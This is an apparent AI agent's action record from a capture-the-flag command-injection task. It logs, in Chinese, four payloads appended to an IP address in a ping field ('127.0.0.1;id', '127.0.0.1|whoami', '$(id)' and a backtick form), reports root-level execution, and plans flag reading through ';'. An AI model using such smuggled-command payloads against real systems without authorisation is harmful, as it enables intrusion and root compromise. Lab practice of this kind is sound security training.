# Action Call Record

## Action

- Name: output_evidence
- Human Readable Thought: 4种payload全部测试完毕，;和|直接回显确认注入存在，记录证据后收口

## Params

```json
{"@action":"output_evidence","evidence":"## 基础命令注入验证结果\n\n| Payload | 分隔符 | 结果 | 响应关键内容 |\n|---------|--------|------|-------------|\n| `127.0.0.1;id` | `;` | **PASS** | `uid=0(root) gid=0(root) groups=0(root)` 直接回显在 `\u003cpre\u003e` 中 |\n| `127.0.0.1|whoami` | `\\|` | **PASS** | `root` 直接回显在 `\u003cpre\u003e` 中 |\n| `127.0.0.1$(id)` | `$()` | **PARTIAL** | 命令替换执行成功，但输出被消费为 ping 参数：`ping: groups=0(root): Name or service not known` |\n| `` 127.0.0.1`id` `` | 反引号 | **PARTIAL** | 同上，命令替换执行成功但输出未直接回显 |\n\n### 结论\n- 命令注入确认存在，`$uid=0(root)` 运行。\n- 有效直接回显向量：`;`（分号）和 `|`（管道），后续 flag 读取优先使用 `;`。\n- `$()` 和反引号证明 shell 元字符未被过滤，但输出进入 ping 参数位，不适合作为直接读取通道。","human_readable_thought":"4种payload全部测试完毕，;和|直接回显确认注入存在，记录证据后收口","identifier":"evidence_injection_verified","next_movements":[{"id":"basic_injection_verify","op":"done"}]}
```

